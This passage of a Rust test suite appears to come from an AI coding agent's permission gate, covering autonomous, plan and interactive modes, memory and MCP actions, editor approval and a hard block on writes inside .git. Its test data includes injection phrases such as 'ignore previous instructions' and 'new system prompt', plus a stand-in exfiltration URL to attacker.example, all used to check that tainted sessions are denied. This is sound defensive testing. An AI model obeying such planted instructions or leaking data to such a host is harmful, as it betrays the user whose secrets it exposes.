        };
        assert!(matches!(
            gate.check(&not_approved).await,
            PermissionDecision::Deny(_)
        ));
        assert_eq!(
            prompter.calls.load(Ordering::SeqCst),
            0,
            "autonomous mode must never fall back to prompting for an unapproved command"
        );
    }

    #[tokio::test]
    async fn autonomous_mode_denies_git_commit_with_no_special_casing() {
        // git_commit's target is a unique commit message every time (Phase 7's
        // design specifically to prevent blanket-approval), so it can never be
        // in the Always-Allow cache — this is a regression test proving the
        // denial falls out of that existing property, not code that could
        // later be "simplified" away.
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::Allow,
            calls: AtomicUsize::new(0),
        });
        let autonomous_mode = AutonomousMode::new();
        autonomous_mode.set_active(true);
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![],
            vec![],
            PlanMode::new(),
            autonomous_mode,
            PathBuf::from("/home/user/project"),
            false,
        );

        let request = PermissionRequest {
            tool_name: "git_commit".to_string(),
            action: ActionKind::Execute,
            target: PermissionTarget::Command {
                program: "git".to_string(),
                args: vec!["commit".to_string(), "-m".to_string(), "anything".to_string()],
            },
            arguments_preview: serde_json::json!({}),
            preview: None,
            diff: None,
        };
        assert!(matches!(gate.check(&request).await, PermissionDecision::Deny(_)));
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 0);
    }

    #[tokio::test]
    async fn autonomous_mode_denies_writes_once_injection_taint_is_flagged() {
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::Allow,
            calls: AtomicUsize::new(0),
        });
        let autonomous_mode = AutonomousMode::new();
        autonomous_mode.set_active(true);
        let injection_taint = InjectionTaint::new();
        injection_taint.flag(InjectionFinding {
            source: "read_file: notes.txt".to_string(),
            matched_pattern: "ignore previous instructions".to_string(),
            excerpt: "...".to_string(),
        });
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![],
            vec![],
            PlanMode::new(),
            autonomous_mode,
            PathBuf::from("/home/user/project"),
            false,
        )
        .with_injection_taint(injection_taint);

        let decision = gate
            .check(&write_request("/home/user/project/src/a.rs"))
            .await;

        let PermissionDecision::Deny(Some(reason)) = decision else {
            panic!("expected a denial with a reason, got {decision:?}");
        };
        assert!(reason.contains("notes.txt"), "reason: {reason}");
        assert_eq!(
            prompter.calls.load(Ordering::SeqCst),
            0,
            "autonomous mode must never prompt"
        );
    }

    #[tokio::test]
    async fn autonomous_mode_denies_pre_approved_commands_once_injection_taint_is_flagged() {
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::Allow,
            calls: AtomicUsize::new(0),
        });
        let autonomous_mode = AutonomousMode::new();
        autonomous_mode.set_active(true);
        let injection_taint = InjectionTaint::new();
        injection_taint.flag(InjectionFinding {
            source: "web_fetch: https://example.com".to_string(),
            matched_pattern: "new system prompt".to_string(),
            excerpt: "...".to_string(),
        });
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![],
            vec![("cargo".to_string(), vec!["build".to_string()])],
            PlanMode::new(),
            autonomous_mode,
            PathBuf::from("/home/user/project"),
            false,
        )
        .with_injection_taint(injection_taint);

        let request = PermissionRequest {
            tool_name: "run_command".to_string(),
            action: ActionKind::Execute,
            target: PermissionTarget::Command {
                program: "cargo".to_string(),
                args: vec!["build".to_string()],
            },
            arguments_preview: serde_json::json!({}),
            preview: None,
            diff: None,
        };
        let decision = gate.check(&request).await;

        assert!(matches!(decision, PermissionDecision::Deny(_)));
    }

    #[tokio::test]
    async fn autonomous_mode_is_unaffected_when_injection_taint_is_never_flagged() {
        // Regression: the new taint check must not change any existing
        // autonomous-mode behavior when nothing has been flagged.
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::Deny(None),
            calls: AtomicUsize::new(0),
        });
        let autonomous_mode = AutonomousMode::new();
        autonomous_mode.set_active(true);
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![],
            vec![],
            PlanMode::new(),
            autonomous_mode,
            PathBuf::from("/home/user/project"),
            false,
        );

        let decision = gate
            .check(&write_request("/home/user/project/src/a.rs"))
            .await;

        assert_eq!(decision, PermissionDecision::Allow);
    }

    #[tokio::test]
    async fn interactive_mode_still_prompts_normally_when_injection_taint_is_flagged() {
        // Explicitly out of scope (design doc): the interactive
        // confirmation modal is unaffected by the taint flag — a human
        // already reviews the raw diff before approving.
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::Allow,
            calls: AtomicUsize::new(0),
        });
        let injection_taint = InjectionTaint::new();
        injection_taint.flag(InjectionFinding {
            source: "read_file: notes.txt".to_string(),
            matched_pattern: "ignore previous instructions".to_string(),
            excerpt: "...".to_string(),
        });
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![],
            vec![],
            PlanMode::new(),
            AutonomousMode::new(),
            PathBuf::from("/home/user/project"),
            false,
        )
        .with_injection_taint(injection_taint);

        let decision = gate
            .check(&write_request("/home/user/project/src/a.rs"))
            .await;

        assert_eq!(decision, PermissionDecision::Allow);
        assert_eq!(
            prompter.calls.load(Ordering::SeqCst),
            1,
            "interactive mode must still prompt"
        );
    }

    #[tokio::test]
    async fn plan_mode_still_wins_over_autonomous_mode_if_both_are_active() {
        // Defense in depth: this is not an expected state (autonomous and
        // plan mode are mutually exclusive at the CLI level, enforced in
        // main.rs), but if it ever happened, the stricter mode must win.
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::Allow,
            calls: AtomicUsize::new(0),
        });
        let plan_mode = PlanMode::new();
        plan_mode.set_active(true);
        let autonomous_mode = AutonomousMode::new();
        autonomous_mode.set_active(true);
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![],
            vec![],
            plan_mode,
            autonomous_mode,
            PathBuf::from("/home/user/project"),
            false,
        );

        let decision = gate
            .check(&write_request("/home/user/project/src/a.rs"))
            .await;
        let PermissionDecision::Deny(Some(reason)) = decision else {
            panic!("expected a plan-mode denial, got {decision:?}");
        };
        assert!(reason.contains("plan mode"));
    }

    #[tokio::test]
    async fn mcp_tool_actions_are_confirm_gated_not_auto_allowed() {
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::Allow,
            calls: AtomicUsize::new(0),
        });
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![],
            vec![],
            PlanMode::new(),
            AutonomousMode::new(),
            PathBuf::from("/home/user/project"),
            false,
        );

        let request = PermissionRequest {
            tool_name: "mcp__filesystem__search_docs".to_string(),
            action: ActionKind::McpTool,
            target: PermissionTarget::Other("search_docs (server: filesystem)".to_string()),
            arguments_preview: serde_json::json!({}),
            preview: None,
            diff: None,
        };

        let decision = gate.check(&request).await;
        assert_eq!(decision, PermissionDecision::Allow);
        // The point of this test: unlike Read/Internal, the prompter was
        // actually invoked — this call did NOT short-circuit to auto-allow.
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 1);
    }

    fn interact_request() -> PermissionRequest {
        PermissionRequest {
            tool_name: "repl_send".to_string(),
            action: ActionKind::Interact,
            target: PermissionTarget::Other("repl session".to_string()),
            arguments_preview: serde_json::json!({}),
            preview: None,
            diff: None,
        }
    }

    #[tokio::test]
    async fn interact_actions_auto_allow_in_act_mode_without_prompting() {
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::Deny(None),
            calls: AtomicUsize::new(0),
        });
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![],
            vec![],
            PlanMode::new(),
            AutonomousMode::new(),
            PathBuf::from("/home/user/project"),
            false,
        );

        let decision = gate.check(&interact_request()).await;
        assert_eq!(decision, PermissionDecision::Allow);
        assert_eq!(
            prompter.calls.load(Ordering::SeqCst),
            0,
            "Interact must auto-allow without prompting"
        );
    }

    #[tokio::test]
    async fn interact_actions_are_denied_during_plan_mode() {
        // Regression test for the leak-through failure mode this tier's
        // placement specifically guards against: a session still running
        // when the user enters plan mode must stop accepting input
        // immediately, not keep auto-allowing because Interact "looks
        // like" Read/Internal.
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::Allow,
            calls: AtomicUsize::new(0),
        });
        let plan_mode = PlanMode::new();
        plan_mode.set_active(true);
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![],
            vec![],
            plan_mode,
            AutonomousMode::new(),
            PathBuf::from("/home/user/project"),
            false,
        );

        let decision = gate.check(&interact_request()).await;
        let PermissionDecision::Deny(Some(reason)) = decision else {
            panic!("expected a plan-mode denial, got {decision:?}");
        };
        assert!(reason.contains("plan mode"));
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 0);
    }

    #[tokio::test]
    async fn interact_actions_are_denied_in_autonomous_mode() {
        // FakePrompter is set to Allow to prove the denial isn't
        // accidentally coming from the prompter path — autonomous mode
        // must never reach it for an Interact action, mirroring
        // autonomous_mode_denies_mcp_tool_calls_unconditionally.
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::Allow,
            calls: AtomicUsize::new(0),
        });
        let autonomous_mode = AutonomousMode::new();
        autonomous_mode.set_active(true);
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![],
            vec![],
            PlanMode::new(),
            autonomous_mode,
            PathBuf::from("/home/user/project"),
            false,
        );

        let decision = gate.check(&interact_request()).await;
        let PermissionDecision::Deny(Some(reason)) = decision else {
            panic!("expected an autonomous-mode denial, got {decision:?}");
        };
        assert!(reason.contains("autonomous"), "reason: {reason}");
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 0);
    }

    #[tokio::test]
    async fn autonomous_mode_denies_mcp_tool_calls_unconditionally() {
        // Regression test for the final-review finding: in autonomous mode,
        // every MCP tool call must be denied outright — there is no
        // pre-approval tier for MCP tools (unlike Command), and autonomous
        // mode never prompts a human. The FakePrompter is configured to
        // Allow to prove the denial isn't accidentally coming from the
        // prompter path (autonomous mode must never reach it at all).
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::Allow,
            calls: AtomicUsize::new(0),
        });
        let autonomous_mode = AutonomousMode::new();
        autonomous_mode.set_active(true);
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![],
            vec![],
            PlanMode::new(),
            autonomous_mode,
            PathBuf::from("/home/user/project"),
            false,
        );

        let request = PermissionRequest {
            tool_name: "mcp__filesystem__search_docs".to_string(),
            action: ActionKind::McpTool,
            target: PermissionTarget::Other("search_docs (server: filesystem)".to_string()),
            arguments_preview: serde_json::json!({}),
            preview: None,
            diff: None,
        };

        let decision = gate.check(&request).await;
        let PermissionDecision::Deny(Some(reason)) = decision else {
            panic!("expected an MCP-tool denial with a reason, got {decision:?}");
        };
        assert!(reason.contains("autonomous"), "reason: {reason}");
        assert_eq!(
            prompter.calls.load(Ordering::SeqCst),
            0,
            "autonomous mode must never prompt, even for MCP tool calls"
        );
    }

    fn memory_request() -> PermissionRequest {
        PermissionRequest {
            tool_name: "remember_preference".to_string(),
            action: ActionKind::Memory,
            target: PermissionTarget::Other("your global preferences (AGENTS.md)".to_string()),
            arguments_preview: serde_json::json!({}),
            preview: None,
            diff: None,
        }
    }

    #[tokio::test]
    async fn autonomous_mode_denies_memory_actions_unconditionally() {
        // Mirrors autonomous_mode_denies_mcp_tool_calls_unconditionally
        // exactly: the FakePrompter is configured to Allow, to prove the
        // denial isn't accidentally coming from the prompter path —
        // autonomous mode must never reach it at all for a Memory action.
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::Allow,
            calls: AtomicUsize::new(0),
        });
        let autonomous_mode = AutonomousMode::new();
        autonomous_mode.set_active(true);
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![],
            vec![],
            PlanMode::new(),
            autonomous_mode,
            PathBuf::from("/home/user/project"),
            false,
        );

        let decision = gate.check(&memory_request()).await;
        assert!(matches!(decision, PermissionDecision::Deny(_)));
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 0);
    }

    #[tokio::test]
    async fn memory_actions_are_never_cached_even_after_always_allow() {
        // Mirrors always_allow_caches_per_exact_target_only's structure,
        // but proves the OPPOSITE property for ActionKind::Memory: two
        // calls with the identical (fixed) target must both reach the
        // prompter — `calls` must be 2, not 1 — since a fixed target
        // description means "same target" would otherwise wrongly imply
        // "same proposed content" the way it correctly does for
        // PermissionTarget::Path.
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::AllowAlways,
            calls: AtomicUsize::new(0),
        });
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![],
            vec![],
            PlanMode::new(),
            AutonomousMode::new(),
            PathBuf::from("/home/user/project"),
            false,
        );

        let first = gate.check(&memory_request()).await;
        assert_eq!(first, PermissionDecision::AllowAlways);
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 1);

        let second = gate.check(&memory_request()).await;
        assert_eq!(second, PermissionDecision::AllowAlways);
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 2);
    }

    fn persistent_memory_request(topic: &str) -> PermissionRequest {
        PermissionRequest {
            tool_name: "memory_write".to_string(),
            action: ActionKind::PersistentMemory,
            target: PermissionTarget::Other(topic.to_string()),
            arguments_preview: serde_json::json!({}),
            preview: None,
            diff: None,
        }
    }

    #[tokio::test]
    async fn autonomous_mode_denies_persistent_memory_actions_unconditionally() {
        // Mirrors autonomous_mode_denies_memory_actions_unconditionally
        // exactly, for the new ActionKind — memory_write/memory_forget
        // persist outside the project with no checkpoint/rollback net,
        // same reasoning as remember_preference's ActionKind::Memory.
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::Allow,
            calls: AtomicUsize::new(0),
        });
        let autonomous_mode = AutonomousMode::new();
        autonomous_mode.set_active(true);
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![],
            vec![],
            PlanMode::new(),
            autonomous_mode,
            PathBuf::from("/home/user/project"),
            false,
        );

        let decision = gate.check(&persistent_memory_request("project:flaky-tests")).await;

        assert!(matches!(decision, PermissionDecision::Deny(_)));
        assert_eq!(
            prompter.calls.load(Ordering::SeqCst),
            0,
            "autonomous mode must never prompt for a PersistentMemory action"
        );
    }

    #[tokio::test]
    async fn persistent_memory_actions_are_cached_unlike_plain_memory_actions() {
        // The key difference from ActionKind::Memory: here the target
        // (topic string) genuinely varies per call, so per-topic
        // Always-Allow caching is safe and intended.
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::AllowAlways,
            calls: AtomicUsize::new(0),
        });
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![],
            vec![],
            PlanMode::new(),
            AutonomousMode::new(),
            PathBuf::from("/home/user/project"),
            false,
        );

        let first = gate.check(&persistent_memory_request("project:flaky-tests")).await;
        assert_eq!(first, PermissionDecision::AllowAlways);
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 1);

        let second = gate.check(&persistent_memory_request("project:flaky-tests")).await;
        assert_eq!(second, PermissionDecision::AllowAlways);
        assert_eq!(
            prompter.calls.load(Ordering::SeqCst),
            1,
            "same exact topic should be cached, unlike ActionKind::Memory"
        );

        let third = gate.check(&persistent_memory_request("project:other-topic")).await;
        assert_eq!(third, PermissionDecision::AllowAlways);
        assert_eq!(
            prompter.calls.load(Ordering::SeqCst),
            2,
            "a different topic must still prompt"
        );
    }

    #[test]
    fn memory_actions_are_not_affected_by_deny_paths() {
        let gate = ConfirmationGate::new(
            Arc::new(FakePrompter {
                response: UserResponse::Allow,
                calls: AtomicUsize::new(0),
            }),
            vec![PathBuf::from("/home/user/.config/aivyx-coder")],
            vec![],
            PlanMode::new(),
            AutonomousMode::new(),
            PathBuf::from("/home/user/project"),
            false,
        );

        // A Memory action's target is PermissionTarget::Other, never
        // Path — denied_path (confirmation.rs:130-134) only matches Path,
        // so this must be false regardless of deny_paths content.
        assert!(gate.denied_path(&memory_request()).is_none());
    }

    #[tokio::test]
    async fn deny_paths_still_wins_over_autonomous_mode() {
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::Allow,
            calls: AtomicUsize::new(0),
        });
        let autonomous_mode = AutonomousMode::new();
        autonomous_mode.set_active(true);
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![PathBuf::from("/home/user/project/secret")],
            vec![],
            PlanMode::new(),
            autonomous_mode,
            PathBuf::from("/home/user/project"),
            false,
        );

        let decision = gate
            .check(&write_request("/home/user/project/secret/key"))
            .await;
        let PermissionDecision::Deny(Some(reason)) = decision else {
            panic!("expected a deny_paths denial, got {decision:?}");
        };
        assert!(reason.contains("deny_paths"));
    }

    /// A prompter that never resolves — used to prove the editor-response
    /// branch of the race can win deterministically, without any timing
    /// dependency on how fast a "normal" prompter would answer.
    struct NeverPrompter;

    #[async_trait]
    impl PermissionPrompter for NeverPrompter {
        async fn prompt(&self, _request: &PermissionRequest) -> UserResponse {
            std::future::pending::<()>().await;
            unreachable!("NeverPrompter must never resolve")
        }
    }

    #[tokio::test]
    async fn editor_response_wins_when_terminal_never_answers() {
        let cwd_dir = tempfile::tempdir().unwrap();
        let gate = ConfirmationGate::new(
            Arc::new(NeverPrompter),
            vec![],
            vec![],
            PlanMode::new(),
            AutonomousMode::new(),
            cwd_dir.path().to_path_buf(),
            true,
        );

        let request = PermissionRequest {
            tool_name: "write_file".to_string(),
            action: ActionKind::Write,
            target: PermissionTarget::Path(cwd_dir.path().join("a.rs")),
            arguments_preview: serde_json::json!({}),
            preview: None,
            diff: Some(crate::DiffContent {
                old_content: "old\n".to_string(),
                new_content: "new\n".to_string(),
            }),
        };

        // Poll the request file until it appears, extract the request_id
        // the gate generated, then answer it — mirroring what a real
        // editor plugin would do.
        let req_path = editor_approval::request_path(cwd_dir.path()).unwrap();
        let resp_path = editor_approval::response_path(cwd_dir.path()).unwrap();
        let answer_task = tokio::spawn(async move {
            let request_id = loop {
                if let Ok(content) = tokio::fs::read_to_string(&req_path).await {
                    let value: serde_json::Value = serde_json::from_str(&content).unwrap();
                    break value["request_id"].as_str().unwrap().to_string();
                }
                tokio::time::sleep(std::time::Duration::from_millis(20)).await;
            };
            let response_json = format!(
                r#"{{ "schema_version": 1, "request_id": "{request_id}", "decision": "allow" }}"#
            );
            tokio::fs::write(&resp_path, response_json).await.unwrap();
        });

        let decision = gate.check(&request).await;
        answer_task.await.unwrap();

        assert_eq!(decision, PermissionDecision::Allow);
    }

    #[tokio::test]
    async fn terminal_still_answers_when_editor_approval_is_disabled() {
        let cwd_dir = tempfile::tempdir().unwrap();
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::Allow,
            calls: AtomicUsize::new(0),
        });
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![],
            vec![],
            PlanMode::new(),
            AutonomousMode::new(),
            cwd_dir.path().to_path_buf(),
            false,
        );

        let request = PermissionRequest {
            tool_name: "write_file".to_string(),
            action: ActionKind::Write,
            target: PermissionTarget::Path(cwd_dir.path().join("a.rs")),
            arguments_preview: serde_json::json!({}),
            preview: None,
            diff: Some(crate::DiffContent {
                old_content: "old\n".to_string(),
                new_content: "new\n".to_string(),
            }),
        };

        let decision = gate.check(&request).await;
        assert_eq!(decision, PermissionDecision::Allow);
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 1);

        // No pending-request file should ever have been written.
        let req_path = editor_approval::request_path(cwd_dir.path()).unwrap();
        assert!(!req_path.exists());
    }

    #[tokio::test]
    async fn no_structured_diff_falls_back_to_the_terminal_even_when_enabled() {
        let cwd_dir = tempfile::tempdir().unwrap();
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::Deny(None),
            calls: AtomicUsize::new(0),
        });
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![],
            vec![],
            PlanMode::new(),
            AutonomousMode::new(),
            cwd_dir.path().to_path_buf(),
            true,
        );

        // A Write action with diff: None (the binary-file gap) has no
        // pending content to offer the editor at all.
        let request = PermissionRequest {
            tool_name: "write_file".to_string(),
            action: ActionKind::Write,
            target: PermissionTarget::Path(cwd_dir.path().join("a.bin")),
            arguments_preview: serde_json::json!({}),
            preview: None,
            diff: None,
        };

        let decision = gate.check(&request).await;
        assert!(matches!(decision, PermissionDecision::Deny(_)));
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 1);
    }

    #[tokio::test]
    async fn always_allow_from_the_editor_populates_the_same_cache() {
        let cwd_dir = tempfile::tempdir().unwrap();
        let gate = ConfirmationGate::new(
            Arc::new(NeverPrompter),
            vec![],
            vec![],
            PlanMode::new(),
            AutonomousMode::new(),
            cwd_dir.path().to_path_buf(),
            true,
        );

        let target_path = cwd_dir.path().join("a.rs");
        let request = PermissionRequest {
            tool_name: "write_file".to_string(),
            action: ActionKind::Write,
            target: PermissionTarget::Path(target_path.clone()),
            arguments_preview: serde_json::json!({}),
            preview: None,
            diff: Some(crate::DiffContent {
                old_content: "old\n".to_string(),
                new_content: "new\n".to_string(),
            }),
        };

        let req_path = editor_approval::request_path(cwd_dir.path()).unwrap();
        let resp_path = editor_approval::response_path(cwd_dir.path()).unwrap();
        let answer_task = tokio::spawn(async move {
            let request_id = loop {
                if let Ok(content) = tokio::fs::read_to_string(&req_path).await {
                    let value: serde_json::Value = serde_json::from_str(&content).unwrap();
                    break value["request_id"].as_str().unwrap().to_string();
                }
                tokio::time::sleep(std::time::Duration::from_millis(20)).await;
            };
            let response_json = format!(
                r#"{{ "schema_version": 1, "request_id": "{request_id}", "decision": "always_allow" }}"#
            );
            tokio::fs::write(&resp_path, response_json).await.unwrap();
        });

        let decision = gate.check(&request).await;
        answer_task.await.unwrap();
        assert_eq!(decision, PermissionDecision::AllowAlways);

        // Second identical request must now hit the Always-Allow cache
        // without writing a new pending-request file at all.
        let decision2 = gate.check(&request).await;
        assert_eq!(decision2, PermissionDecision::AllowAlways);
        assert!(
            !editor_approval::request_path(cwd_dir.path()).unwrap().exists(),
            "cached Always-Allow must short-circuit before ever reaching the editor race"
        );
    }

    #[tokio::test]
    async fn both_files_are_deleted_after_resolution() {
        let cwd_dir = tempfile::tempdir().unwrap();
        let gate = ConfirmationGate::new(
            Arc::new(NeverPrompter),
            vec![],
            vec![],
            PlanMode::new(),
            AutonomousMode::new(),
            cwd_dir.path().to_path_buf(),
            true,
        );

        let request = PermissionRequest {
            tool_name: "write_file".to_string(),
            action: ActionKind::Write,
            target: PermissionTarget::Path(cwd_dir.path().join("a.rs")),
            arguments_preview: serde_json::json!({}),
            preview: None,
            diff: Some(crate::DiffContent {
                old_content: "old\n".to_string(),
                new_content: "new\n".to_string(),
            }),
        };

        let req_path = editor_approval::request_path(cwd_dir.path()).unwrap();
        let resp_path = editor_approval::response_path(cwd_dir.path()).unwrap();
        let resp_path_for_task = resp_path.clone();
        let req_path_for_task = req_path.clone();
        let answer_task = tokio::spawn(async move {
            let request_id = loop {
                if let Ok(content) = tokio::fs::read_to_string(&req_path_for_task).await {
                    let value: serde_json::Value = serde_json::from_str(&content).unwrap();
                    break value["request_id"].as_str().unwrap().to_string();
                }
                tokio::time::sleep(std::time::Duration::from_millis(20)).await;
            };
            let response_json = format!(
                r#"{{ "schema_version": 1, "request_id": "{request_id}", "decision": "deny" }}"#
            );
            tokio::fs::write(&resp_path_for_task, response_json).await.unwrap();
        });

        gate.check(&request).await;
        answer_task.await.unwrap();

        assert!(!req_path.exists(), "request file must be deleted after resolution");
        assert!(!resp_path.exists(), "response file must be deleted after resolution");
    }

    fn network_request(target: &str) -> PermissionRequest {
        PermissionRequest {
            tool_name: "web_fetch".to_string(),
            action: ActionKind::Network,
            target: PermissionTarget::Other(target.to_string()),
            arguments_preview: serde_json::json!({}),
            preview: None,
            diff: None,
        }
    }

    #[tokio::test]
    async fn network_action_is_denied_in_plan_mode() {
        // Locks in the fix: web_fetch/web_search declared ActionKind::Read
        // before this, hitting the Read|Internal auto-allow fast path
        // *before* the plan-mode check below ever ran. Network is
        // deliberately excluded from that fast path, so plan mode's
        // unconditional deny for anything past it now actually applies.
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::Allow,
            calls: AtomicUsize::new(0),
        });
        let plan_mode = PlanMode::new();
        plan_mode.set_active(true);
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![],
            vec![],
            plan_mode,
            AutonomousMode::new(),
            PathBuf::from("/home/user/project"),
            false,
        );

        let decision = gate.check(&network_request("https://example.com")).await;

        assert!(matches!(decision, PermissionDecision::Deny(_)));
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 0);
    }

    #[tokio::test]
    async fn network_action_is_denied_when_session_is_injection_tainted_in_autonomous_mode() {
        // Mirrors autonomous_mode_denies_writes_once_injection_taint_is_flagged
        // above, but for Network -- a tainted session must not be able to
        // exfiltrate data via an outbound fetch with zero prompts.
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::Allow,
            calls: AtomicUsize::new(0),
        });
        let autonomous_mode = AutonomousMode::new();
        autonomous_mode.set_active(true);
        let injection_taint = InjectionTaint::new();
        injection_taint.flag(InjectionFinding {
            source: "read_file: notes.txt".to_string(),
            matched_pattern: "ignore previous instructions".to_string(),
            excerpt: "...".to_string(),
        });
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![],
            vec![],
            PlanMode::new(),
            autonomous_mode,
            PathBuf::from("/home/user/project"),
            false,
        )
        .with_injection_taint(injection_taint);

        let decision = gate
            .check(&network_request("https://attacker.example/?leak=secret"))
            .await;

        let PermissionDecision::Deny(Some(reason)) = decision else {
            panic!("expected a denial with a reason, got {decision:?}");
        };
        assert!(reason.contains("notes.txt"), "reason: {reason}");
        assert_eq!(
            prompter.calls.load(Ordering::SeqCst),
            0,
            "autonomous mode must never prompt"
        );
    }

    #[tokio::test]
    async fn network_action_is_still_auto_allowed_in_plain_interactive_mode() {
        // No plan mode, no autonomous mode, no taint -- proves the fix
        // doesn't regress ordinary UX (no new prompt for a routine,
        // untainted fetch).
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::Deny(None),
            calls: AtomicUsize::new(0),
        });
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![],
            vec![],
            PlanMode::new(),
            AutonomousMode::new(),
            PathBuf::from("/home/user/project"),
            false,
        );

        let decision = gate.check(&network_request("https://example.com")).await;

        assert_eq!(decision, PermissionDecision::Allow);
        assert_eq!(
            prompter.calls.load(Ordering::SeqCst),
            0,
            "Network must be auto-allowed with no prompt in plain interactive use"
        );
    }

    #[tokio::test]
    async fn a_flagged_interactive_session_asks_before_a_network_action() {
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::Allow,
            calls: AtomicUsize::new(0),
        });
        let taint = InjectionTaint::new();
        taint.flag(InjectionFinding {
            source: "web_fetch: page".to_string(),
            matched_pattern: "ignore previous instructions".to_string(),
            excerpt: "...".to_string(),
        });
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![],
            vec![],
            PlanMode::new(),
            AutonomousMode::new(),
            PathBuf::from("/home/user/project"),
            false,
        )
        .with_injection_taint(taint);

        let decision = gate.check(&network_request("https://example.com")).await;

        assert_eq!(decision, PermissionDecision::Allow);
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 1, "a flagged session must be asked");
    }

    // --- .git metadata hard-deny (audit finding A1) ---

    #[tokio::test]
    async fn a_write_inside_dot_git_is_denied_without_prompting_in_interactive_mode() {
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::Allow,
            calls: AtomicUsize::new(0),
        });
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![],
            vec![],
            PlanMode::new(),
            AutonomousMode::new(),
            PathBuf::from("/home/user/project"),
            false,
        );

        let decision = gate
            .check(&write_request("/home/user/project/.git/config"))
            .await;

        let PermissionDecision::Deny(Some(reason)) = decision else {
            panic!("expected a denial with a reason, got {decision:?}");
        };
        assert!(reason.contains(".git"), "reason: {reason}");
        assert_eq!(
            prompter.calls.load(Ordering::SeqCst),
            0,
            "the prompter must never be called for a .git metadata write"
        );
    }

    #[tokio::test]
    async fn a_write_inside_dot_git_is_denied_in_plan_mode() {
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::Allow,
            calls: AtomicUsize::new(0),
        });
        let plan_mode = PlanMode::new();
        plan_mode.set_active(true);
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![],
            vec![],
            plan_mode,
            AutonomousMode::new(),
            PathBuf::from("/home/user/project"),
            false,
        );

        let decision = gate
            .check(&write_request("/home/user/project/.git/hooks/pre-commit"))
            .await;

        assert!(matches!(decision, PermissionDecision::Deny(_)));
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 0);
    }

    #[tokio::test]
    async fn a_write_inside_dot_git_is_denied_in_autonomous_mode() {
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::Allow,
            calls: AtomicUsize::new(0),
        });
        let autonomous_mode = AutonomousMode::new();
        autonomous_mode.set_active(true);
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![],
            vec![],
            PlanMode::new(),
            autonomous_mode,
            PathBuf::from("/home/user/project"),
            false,
        );

        // Inside cwd, so it would otherwise be auto-allowed by the
        // autonomous-mode worktree check -- the .git tier must win first.
        let decision = gate
            .check(&write_request("/home/user/project/.git/config"))
            .await;

        assert!(matches!(decision, PermissionDecision::Deny(_)));
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 0);
    }

    #[tokio::test]
    async fn a_move_whose_destination_only_is_inside_dot_git_is_denied() {
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::Allow,
            calls: AtomicUsize::new(0),
        });
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![],
            vec![],
            PlanMode::new(),
            AutonomousMode::new(),
            PathBuf::from("/home/user/project"),
            false,
        );

        let decision = gate
            .check(&move_request(
                "/home/user/project/notes.txt",
                "/home/user/project/.git/hooks/post-checkout",
            ))
            .await;

        assert!(matches!(decision, PermissionDecision::Deny(_)));
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 0);
    }

    #[tokio::test]
    async fn reading_inside_dot_git_is_unaffected() {
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::Deny(None),
            calls: AtomicUsize::new(0),
        });
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![],
            vec![],
            PlanMode::new(),
            AutonomousMode::new(),
